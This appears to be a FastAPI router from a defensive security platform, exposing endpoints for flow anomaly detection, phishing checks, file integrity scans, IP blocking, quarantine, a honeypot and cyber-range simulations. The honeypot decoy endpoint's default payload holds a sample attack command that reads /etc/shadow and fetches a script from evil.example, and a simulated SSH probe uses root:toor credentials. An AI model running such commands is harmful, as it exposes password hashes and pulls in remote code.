"""Endpoints for all Core CyberSentinel Security Modules & Cyber Range."""

from __future__ import annotations

from typing import Dict, Optional
from fastapi import APIRouter, Depends, HTTPException, Request
from pydantic import BaseModel, Field
from sqlalchemy.orm import Session

from app.agents.orchestrator import orchestrator
from app.config import MONITORED_DIR
from app.database import BlockedIP, HoneypotLog, QuarantinedFile, User, get_db
from app.modules.automated_defense import (
    block_ip_address,
    quarantine_file,
    restore_quarantined_file,
    unblock_ip_address,
)
from app.modules.cyber_range import SCENARIOS, materialize_ransomware_artifact
from app.modules.honeypot import record_honeypot_hit
from app.modules.network_ids import analyze_network_flow, inspect_live_connections
from app.modules.phishing_analyzer import analyze_email, analyze_url
from app.modules.ransomware_fim import scan_monitored_directory
from app.modules.threat_intel import get_threat_feed_summary, lookup_indicator
from app.security import get_current_user, require_roles


router = APIRouter(prefix="/api/modules", tags=["Security Modules"])


class FlowAnalysisRequest(BaseModel):
    source_ip: str = "192.168.1.50"
    target_asset: str = "app-server-01"
    packet_rate: float = 25.0
    byte_rate: float = 120.0
    dst_port_entropy: float = 1.2
    syn_ack_ratio: float = 1.05
    failed_auth_count: float = 0.0
    avg_payload_size: float = 512.0
    unique_dst_ports: float = 2.0
    duration_sec: float = 12.0
    trigger_pipeline: bool = True


class PhishingURLRequest(BaseModel):
    url: str = Field(min_length=4, max_length=1024)
    trigger_pipeline: bool = True


class PhishingEmailRequest(BaseModel):
    sender: str
    subject: str
    body: str
    trigger_pipeline: bool = True


class IntelLookupRequest(BaseModel):
    indicator: str = Field(min_length=2, max_length=256)
    indicator_type: str = "auto"


class BlockIPRequest(BaseModel):
    ip_address: str = Field(min_length=3, max_length=64)
    reason: str = "Manual SOC block policy"


class QuarantineRequest(BaseModel):
    file_path: str
    reason: str = "Manual SOC quarantine"


class SandboxFileCreateRequest(BaseModel):
    filename: str = Field(min_length=1, max_length=120)
    content: str = ""
    simulate_encrypted: bool = False


class CyberRangeRunRequest(BaseModel):
    scenario_id: str


@router.post("/network/analyze-flow")
async def api_analyze_flow(
    payload: FlowAnalysisRequest,
    user: User = Depends(require_roles(["admin", "analyst"])),
    db: Session = Depends(get_db),
):
    features = {
        "packet_rate": payload.packet_rate,
        "byte_rate": payload.byte_rate,
        "dst_port_entropy": payload.dst_port_entropy,
        "syn_ack_ratio": payload.syn_ack_ratio,
        "failed_auth_count": payload.failed_auth_count,
        "avg_payload_size": payload.avg_payload_size,
        "unique_dst_ports": payload.unique_dst_ports,
        "duration_sec": payload.duration_sec,
    }
    res = analyze_network_flow(features)
    incident = None
    if payload.trigger_pipeline and res["is_anomalous"]:
        incident = await orchestrator.process_security_incident(
            db,
            source_module="ml_detector",
            category=res["predicted_class"],
            title=f"ML Anomaly: {res['predicted_class']} Flow Detected",
            description=(
                f"Hybrid IsolationForest + PyTorch Autoencoder flagged flow from {payload.source_ip} "
                f"(risk={res['risk_score']:.2f}, AE_MSE={res['autoencoder_recon_error']:.4f})."
            ),
            source_ip=payload.source_ip,
            target_asset=payload.target_asset,
            flow_features=features,
        )
    return {"analysis": res, "incident": incident}


@router.get("/network/live")
def api_live_network(user: User = Depends(get_current_user)):
    return inspect_live_connections(limit=30)


@router.post("/phishing/analyze-url")
async def api_analyze_url(
    payload: PhishingURLRequest,
    user: User = Depends(get_current_user),
    db: Session = Depends(get_db),
):
    res = analyze_url(payload.url)
    incident = None
    if payload.trigger_pipeline and res["verdict"] in ("phishing", "suspicious"):
        incident = await orchestrator.process_security_incident(
            db,
            source_module="phishing",
            category="Phishing",
            title=f"Phishing URL Detected ({res['host'] or payload.url[:40]})",
            description="Indicators: " + ("; ".join(res["indicators"]) or "Heuristic risk threshold exceeded"),
            source_ip="91.132.147.208",
            target_asset="mail-gateway-01",
            override_risk=max(0.55, res["risk_score"]),
            auto_defend=False,
        )
    return {"analysis": res, "incident": incident}


@router.post("/phishing/analyze-email")
async def api_analyze_email(
    payload: PhishingEmailRequest,
    user: User = Depends(get_current_user),
    db: Session = Depends(get_db),
):
    res = analyze_email(payload.sender, payload.subject, payload.body)
    incident = None
    if payload.trigger_pipeline and res["verdict"] in ("phishing", "suspicious"):
        incident = await orchestrator.process_security_incident(
            db,
            source_module="phishing",
            category="Phishing",
            title=f"Phishing Email Flagged: {payload.subject[:64]}",
            description="Indicators: " + ("; ".join(res["indicators"]) or "Social-engineering score exceeded"),
            source_ip="91.132.147.208",
            target_asset="mail-gateway-01",
            override_risk=max(0.55, res["risk_score"]),
            auto_defend=False,
        )
    return {"analysis": res, "incident": incident}


@router.get("/fim/scan")
async def api_fim_scan(
    rebaseline: bool = False,
    user: User = Depends(get_current_user),
    db: Session = Depends(get_db),
):
    if rebaseline and user.role not in ("admin", "analyst"):
        raise HTTPException(status_code=403, detail="Only analyst/admin can update SHA-256 baselines")
    scan = scan_monitored_directory(db, update_baseline=rebaseline)
    triggered = []
    for alert in scan["alerts"]:
        inc = await orchestrator.process_security_incident(
            db,
            source_module="ransomware" if alert["severity"] == "critical" else "fim",
            category="Ransomware" if alert["severity"] == "critical" else "FileTampering",
            title=f"FIM/Ransomware Alert: {alert['file_path']}",
            description=f"{alert['reason']} (entropy={alert['entropy']}, sha256={alert['sha256_hash'][:16]}...)",
            source_ip="10.0.2.47",
            target_asset="fileserver-sandbox-01",
            override_risk=0.92 if alert["severity"] == "critical" else 0.74,
            quarantine_target_file=alert["file_path"] if alert["severity"] == "critical" else None,
        )
        triggered.append(inc["event"]["event_uid"])
    scan["triggered_incidents"] = triggered
    return scan


@router.post("/fim/sandbox-test-file")
def api_create_sandbox_file(
    payload: SandboxFileCreateRequest,
    user: User = Depends(require_roles(["admin", "analyst"])),
):
    import os
    safe_name = payload.filename.replace("..", "").replace("/", "_").replace("\\", "_")
    target = (MONITORED_DIR / safe_name).resolve()
    if MONITORED_DIR.resolve() not in target.parents:
        raise HTTPException(status_code=400, detail="Invalid filename")
    if payload.simulate_encrypted:
        target.write_bytes(os.urandom(2048))
    else:
        target.write_text(payload.content or "Modified content test", encoding="utf-8")
    return {"created": safe_name, "simulate_encrypted": payload.simulate_encrypted}


@router.get("/intel/feed")
def api_intel_feed(user: User = Depends(get_current_user)):
    return {"indicators": get_threat_feed_summary()}


@router.post("/intel/lookup")
async def api_intel_lookup(payload: IntelLookupRequest, user: User = Depends(get_current_user)):
    return await lookup_indicator(payload.indicator, payload.indicator_type)


@router.get("/honeypot/logs")
def api_honeypot_logs(user: User = Depends(get_current_user), db: Session = Depends(get_db)):
    rows = db.query(HoneypotLog).order_by(HoneypotLog.timestamp.desc()).limit(50).all()
    return {
        "logs": [
            {
                "id": r.id,
                "timestamp": r.timestamp.isoformat(),
                "service": r.service,
                "attacker_ip": r.attacker_ip,
                "attacker_port": r.attacker_port,
                "username_tried": r.username_tried,
                "payload_preview": r.payload_preview,
                "threat_level": r.threat_level,
            }
            for r in rows
        ]
    }


@router.post("/honeypot/decoy-trap")
async def api_honeypot_decoy_trap(
    request: Request,
    username: str = "admin",
    payload: str = "cat /etc/shadow && curl http://evil.example/payload.sh",
    db: Session = Depends(get_db),
):
    """Unauthenticated HTTP decoy trap endpoint capturing unauthorized probes."""
    client_ip = request.client.host if request.client else "45.155.205.93"
    hit = record_honeypot_hit(
        service="HTTP-Admin-Trap",
        attacker_ip=client_ip,
        attacker_port=0,
        username_tried=username,
        payload_preview=payload,
        db=db,
    )
    inc = await orchestrator.process_security_incident(
        db,
        source_module="honeypot",
        category="HoneypotTrap",
        title="Honeypot Admin Decoy Trap Triggered",
        description=f"Attacker probe from {client_ip} tried user '{username}' with payload '{payload[:80]}'",
        source_ip=client_ip,
        target_asset="decoy-http-admin",
        override_risk=0.86,
    )
    return {"captured": hit, "incident_uid": inc["event"]["event_uid"]}


@router.get("/defense/state")
def api_defense_state(user: User = Depends(get_current_user), db: Session = Depends(get_db)):
    blocked = db.query(BlockedIP).order_by(BlockedIP.blocked_at.desc()).all()
    quarantined = db.query(QuarantinedFile).order_by(QuarantinedFile.quarantined_at.desc()).all()
    return {
        "blocked_ips": [
            {
                "id": b.id,
                "ip_address": b.ip_address,
                "reason": b.reason,
                "risk_score": b.risk_score,
                "blocked_by": b.blocked_by,
                "policy_action": b.policy_action,
                "active": b.active,
                "blocked_at": b.blocked_at.isoformat(),
            }
            for b in blocked
        ],
        "quarantined_files": [
            {
                "id": q.id,
                "original_path": q.original_path,
                "quarantine_path": q.quarantine_path,
                "sha256_hash": q.sha256_hash,
                "entropy": q.entropy,
                "reason": q.reason,
                "status": q.status,
                "quarantined_by": q.quarantined_by,
                "quarantined_at": q.quarantined_at.isoformat(),
            }
            for q in quarantined
        ],
    }


@router.post("/defense/block-ip")
def api_block_ip(
    payload: BlockIPRequest,
    user: User = Depends(require_roles(["admin", "analyst"])),
    db: Session = Depends(get_db),
):
    return block_ip_address(db, payload.ip_address, payload.reason, risk_score=0.95, actor=f"SOC ({user.username})")


@router.post("/defense/unblock-ip")
def api_unblock_ip(
    payload: BlockIPRequest,
    user: User = Depends(require_roles(["admin", "analyst"])),
    db: Session = Depends(get_db),
):
    ok = unblock_ip_address(db, payload.ip_address)
    if not ok:
        raise HTTPException(status_code=404, detail="IP not found in blocklist")
    return {"ip_address": payload.ip_address, "active": False}


@router.post("/defense/quarantine")
def api_quarantine_file(
    payload: QuarantineRequest,
    user: User = Depends(require_roles(["admin", "analyst"])),
    db: Session = Depends(get_db),
):
    try:
        return quarantine_file(db, payload.file_path, payload.reason, actor=f"SOC ({user.username})")
    except FileNotFoundError as exc:
        raise HTTPException(status_code=404, detail=str(exc))


@router.post("/defense/restore/{quarantine_id}")
def api_restore_file(
    quarantine_id: int,
    user: User = Depends(require_roles(["admin"])),
    db: Session = Depends(get_db),
):
    try:
        return restore_quarantined_file(db, quarantine_id)
    except FileNotFoundError as exc:
        raise HTTPException(status_code=404, detail=str(exc))


@router.get("/cyber-range/scenarios")
def api_list_scenarios(user: User = Depends(get_current_user)):
    return {
        "scenarios": [
            {"id": sid, "name": s["name"], "category": s["category"], "description": s["description"]}
            for sid, s in SCENARIOS.items()
        ]
    }


@router.post("/cyber-range/simulate")
async def api_run_scenario(
    payload: CyberRangeRunRequest,
    user: User = Depends(require_roles(["admin", "analyst"])),
    db: Session = Depends(get_db),
):
    scenario = SCENARIOS.get(payload.scenario_id)
    if not scenario:
        raise HTTPException(status_code=404, detail=f"Unknown scenario '{payload.scenario_id}'")

    quarantine_target: Optional[str] = None
    override_risk: Optional[float] = None

    if payload.scenario_id == "ransomware_burst":
        quarantine_target = materialize_ransomware_artifact()
        scan_monitored_directory(db, update_baseline=False)
        override_risk = 0.96
    elif payload.scenario_id == "spear_phishing":
        phish = analyze_email(scenario["sender"], scenario["subject"], scenario["body"])
        override_risk = max(0.86, phish["risk_score"])
    elif payload.scenario_id == "honeypot_breach":
        record_honeypot_hit(
            service="SSH-Decoy",
            attacker_ip=scenario["source_ip"],
            attacker_port=51822,
            username_tried="root",
            payload_preview="SSH-2.0-libssh_0.9.6 | auth_attempt=root:toor | uname -a",
            db=db,
        )
        override_risk = 0.89

    result = await orchestrator.process_security_incident(
        db,
        source_module=scenario["source_module"],
        category=scenario["category"],
        title=scenario["title"],
        description=scenario["description"],
        source_ip=scenario["source_ip"],
        target_asset=scenario["target_asset"],
        flow_features=scenario.get("flow"),
        override_risk=override_risk,
        quarantine_target_file=quarantine_target,
        auto_defend=True,
    )
    return {"scenario": scenario["name"], **result}
